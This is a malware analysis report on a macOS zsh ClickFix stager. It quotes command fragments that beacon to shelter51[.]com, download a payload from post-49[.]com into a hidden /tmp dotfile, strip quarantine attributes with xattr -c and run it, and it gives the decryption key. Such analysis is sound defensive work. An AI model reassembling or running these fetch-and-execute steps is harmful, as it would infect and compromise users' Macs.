---
title: "Malware Sample Analysis: Unattributed macOS ClickFix stager (other · zsh · 848c85bb)"
published: 2026-11-29
draft: false
description: "Malicious (low confidence): Unattributed macOS ClickFix stager · downloader/dropper · difficulty medium · static-only analysis"
tags: ["downloader","dropper","Script"]
behaviors: ["downloader","dropper"]
formats: ["Script"]
verdict: "恶意"
confidence: "低"
analysisMethod: "Static-only analysis"
category: "恶意样本日报"
lang: "en"
translationOf: "2026-11-29-Unattributed-macOS-ClickFix-stager-848c85bb"
---

> [!WARNING]
> **Verdict: malicious** · family **Unattributed macOS ClickFix stager** (disputed) · confidence **low**
> 
> Aliases: macOS ClickFix dropper, AMOS/MacSync candidate (unconfirmed)
> 
> This file is a macOS zsh dropper. The six embedded hex segments are decrypted with AES-128-CTR using a key derived from MD5('10887'), gunzipped, and yield a second-stage script; the script reports execution events to shelter51[.]com, downloads a hidden executable from post-49[.]com to /tmp/.ahu6mixj, clears extended attributes, grants execute permission and runs it directly. The decryption process is reproducible and the second-stage content is fully readable, which is direct evidence from the sample's own logic.

## At a glance

| Item | Content |
|:--|:--|
| Family | **Unattributed macOS ClickFix stager** · aliases macOS ClickFix dropper, AMOS/MacSync candidate (unconfirmed) · _disputed_ |
| Confidence | **low** |
| Behavior class | downloader · dropper |
| Difficulty | medium |
| First seen | 2026-11-28 06:38:34 |
| Analysis method | Static-only analysis |
| Source | [MalwareBazaar](https://bazaar.abuse.ch/sample/848c85bbc2f1753b9e156b378cd21e57b483b31f3423feca7362faa222a6be0b/) |

## Attack chain

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="attack chain overview" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">Decrypt embedded stage 2</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1027</text>
<text x="613" y="38" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="84" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">Execute decrypted script</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1059.004</text>
<text x="613" y="88" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="134" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">Report paste event</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1071.001</text>
<text x="613" y="138" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="184" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">Download hidden payload</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1105</text>
<text x="613" y="188" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="234" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">Clear extended attributes</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1553.001</text>
<text x="613" y="238" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
</svg>

## Sample identification

| Item | Value |
|:--|:--|
| SHA-256 | `848c85bbc2f1753b9e156b378cd21e57b483b31f3423feca7362faa222a6be0b` |
| MD5 | _Not recorded_ |
| Size | 2,690 bytes (2.6 KB) |
| Type | other · `zsh` |

## Behavior analysis

**9** behaviors in total, each backed by evidence, all available statically.

### 1. Decrypt the embedded stage 2

`T1027` · confidence **high** · static

After concatenating six hex strings that look like configuration, it decrypts them with AES-128-CTR using MD5('10887') as the key and an all-zero IV, then recovers a 1651-byte second-stage zsh script via gunzip.

> **Evidence**: first-stage script off=2384 assembles _blob, off=2487 computes _k, off=2523 executes openssl enc -d -aes-128-ctr -K "$_k" -iv 0...0 | gunzip; the decryption result has a valid gzip magic 1f8b
> 
> **Source**: `ev-000001` · `ev-000003`

### 2. Execute the decrypted script

`T1059.004` · confidence **high** · static

It pipes the decrypted second-stage text to /bin/zsh for interpretation, forming a second execution chain within the script.

> **Evidence**: first-stage script off=2661: print -r -- "$_r" | /bin/zsh
> 
> **Source**: `ev-000001`

### 3. Report paste event

`T1071.001` · confidence **high** · static

Immediately after startup, the script POSTs to the metrics endpoint of shelter51[.]com with custom user and BuildID headers and the event name pasted, telling the operator that the script has been pasted and executed.

> **Evidence**: second stage off=354: curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST -H 'user: AgJv...' -H 'BuildID: AgIW...' hxxps://shelter51[.]com/api/metrics/run?event=pasted, output redirected to /dev/null and run in the background
> 
> **Source**: `ev-000002` · `ev-000003`

### 4. Download hidden payload

`T1105` · confidence **high** · static

It uses curl to download a file from post-49[.]com at /f/9ksbxnvwoj7pts0uxop4sa/01pemlfd, writing first to /tmp/.ahu6mixj.$$, then renaming it to the hidden dotfile /tmp/.ahu6mixj.

> **Evidence**: second stage off=1278: curl -fsSL -o ${w3xlet} ${v0rbyw}, where ${w3xlet}=/tmp/.ahu6mixj.$$ and ${v0rbyw}=hxxps://post-49[.]com/f/9ksbxnvwoj7pts0uxop4sa/01pemlfd, then mv to /tmp/.ahu6mixj
> 
> **Source**: `ev-000002` · `ev-000003`

### 5. Clear extended attributes

`T1553.001` · confidence **high** · static

It runs xattr -c on the downloaded file, removing all extended attributes including the quarantine attribute and weakening macOS Gatekeeper's interception of the downloaded file.

> **Evidence**: second stage off=1198 defines ufs63="xattr", off=1278 calls ${ufs63} -c ${yx2m58}
> 
> **Source**: `ev-000002`

### 6. Grant permission and launch the payload

`T1222.002` · confidence **high** · static

After running chmod +x on the hidden payload, it executes it directly, so the downloaded binary runs within the same script session.

> **Evidence**: second stage off=1238 defines jhv6e="chmod", off=1278: ${jhv6e} +x ${yx2m58} && { ... } && ${yx2m58}
> 
> **Source**: `ev-000002`

### 7. Reside in the temp directory as a dotfile

`T1036.005` · confidence **high** · static

The downloaded file finally lands at /tmp/.ahu6mixj, using a dot prefix to hide the filename and reduce visibility to users and routine inspection.

> **Evidence**: second stage off=1032 and off=1121 concatenate /tmp/.ahu6mixj.$$ and /tmp/.ahu6mixj respectively; off=1278 renames it into place
> 
> **Source**: `ev-000002`

### 8. Report stager completion event

`T1071.001` · confidence **high** · static

After the download and permission grant succeed, it POSTs to shelter51[.]com again with the event name stager and a second set of user and BuildID identifiers, reporting back to the operator that the payload has landed.

> **Evidence**: second stage off=1278: after the download chain succeeds, curl -X POST -H 'user: AgLO...' -H 'BuildID: AgKM...' hxxps://shelter51[.]com/api/metrics/run?event=stager
> 
> **Source**: `ev-000002` · `ev-000003`

### 9. Octal-obfuscated commands

`T1027.010` · confidence **high** · static

Command names such as curl, xxd, openssl, gunzip, xattr and chmod, as well as URLs, are stored as octal escapes in random short variables and are only reconstructed by printf at runtime, evading string detection and manual reading.

> **Evidence**: first-stage script off=917-1026 defines u5bq3/eqxpd/u211n/hqbzm; second stage off=97, 578, 811, 1032, 1121, 1198, 1238 are all printf octal escapes
> 
> **Source**: `ev-000001` · `ev-000002`


## IOC (defanged)

### Network

:::caution
**Pending dynamic verification**: the above addresses were obtained from static analysis; no successful connection or session was observed under the network-isolated analysis environment, and the real C2's responses and delivered content remain unknown.
:::

| Type | Value | Port | Role | Evidence source | Dynamic observation |
|:--|:--|--:|:--|:--|:--|
| http | `hxxps://shelter51[.]com/api/metrics/run?event=pasted` | 443 | panel | static | ⏳ Not observed |
| http | `hxxps://shelter51[.]com/api/metrics/run?event=stager` | 443 | panel | static | ⏳ Not observed |
| http | `hxxps://post-49[.]com/f/9ksbxnvwoj7pts0uxop4sa/01pemlfd` | 443 | download | static | ⏳ Not observed |

### Host

**Drop paths**

- `/tmp/.ahu6mixj.$$`
- `/tmp/.ahu6mixj`
- `/tmp/qxwihu.*`

### Configuration

| Key | Value | Required | Evidence source |
|:--|:--|:--|:--|
| `c2_hosts` | `shelter51[.]com; post-49[.]com` | yes | static |
| `c2_port` | `443` | yes | static |
| `c2_uri` | `/api/metrics/run?event=pasted; /api/metrics/run?event=stager; /f/9ksbxnvwoj7pts0uxop4sa/01pemlfd` | yes | static |
| `encryption_algo` | `AES-128-CTR (IV=0) + gzip` | yes | static |
| `key_derivation` | `MD5(str(((7+240)*(6+36))%70001+513)) = MD5('10887') = 96337d2cb0f87a553196fd9ec2cc66a8` | yes | static |
| `stage2_sha256` | `5f879515b2ee9d25a7bb244434945d0eac368f29eeb44629a28ae26ccc0fd856` | no | static |
| `stage2_path` | `/tmp/.ahu6mixj` | yes | static |
| `payload_filename` | `01pemlfd` | yes | static |
| `http_header_user` | `AgJvFvGVxR8f6FcAIxqPJi3QsHxs6nooCgEt-iYqRBMvYAOJo4pb (event=pasted); AgLOkskAeEOEjV9uCvWmk3zhmQjsMYB0wrooWLaCD4PBqb5f2qmi (event=stager)` | no | static |
| `http_header_buildid` | `AgIWOQz0rDPfUNjOKeCe5XDKMcEaS_W7vofeZjJMWlWc (event=pasted); AgKM9xsLUCKF5pUlwpfOAQVcCMVJd985_x9uhHs7eP8h (event=stager)` | no | static |

## Do not misinterpret

:::important
The following conclusions are **easy to misinterpret**; keep them in mind when citing this report.

- Do not assert that the final payload is a stealer, ransomware or backdoor program: the third-stage file 01pemlfd was not provided with the sample, so its type and functionality cannot be verified.
- Do not claim the sample has actually made outbound connections or has downloaded/executed a payload: this was static-only analysis with offline decryption, and the sample itself was not executed.
- Do not treat shelter51[.]com as the sole C2 or data-return endpoint: the script uses it only for /api/metrics/run event reporting, and the actual payload source is post-49[.]com.
- Do not call this sample a Windows PE malware: the script targets macOS /bin/zsh, xattr and /tmp paths.
:::

## Analysis method and limitations

| Item | Content |
|:--|:--|
| Analysis method | Static-only analysis |
| Unpacking | no |

**Limitations and pending verification**

1. Static-only tier, sample not executed; no runtime process, network or file behavior is available to corroborate.
2. The 01pemlfd referenced by the second-stage script was not obtained, so the final payload's format, family, persistence and stealing/encryption behavior cannot be analyzed.
3. No resolution records, certificates or historical intelligence were queried for shelter51[.]com and post-49[.]com; C2 attribution comes only from hardcoding in the script.
4. The user/BuildID headers are Base64URL-encoded 33/39-byte binary identifiers whose field semantics are not further explained.
5. The decryption result depends on the command-line semantics of macOS's built-in md5/openssl/xxd/gunzip; it was reproduced offline with an independent implementation and confirmed by gzip validation and script syntax checks.

## Evidence index

<details>
<summary>Expand 3 tool evidence entries</summary>

| Evidence ID | Tool | Summary |
|:--|:--|:--|
| `ev-000001` | string extraction | Strings and byte offsets of the first-stage zsh: 32 ASCII strings, including _blob assembly, the AES decryption pipeline and the print \| /bin/zsh execution point. |
| `ev-000002` | string extraction | Strings and byte offsets of the decrypted second-stage zsh: 16 ASCII strings, including two metric reports, the download, xattr, chmod and the execution chain. |
| `ev-000003` | evidence.record | Offline decryption script result: key MD5('10887'), AES-128-CTR with zero IV, gunzip yields the second stage sha256 5f8795..., and mechanical decoding produces three HTTPS URLs and two /tmp paths. |

</details>

---

_The sample in this report is not public; IOCs have been defanged; for security research only._
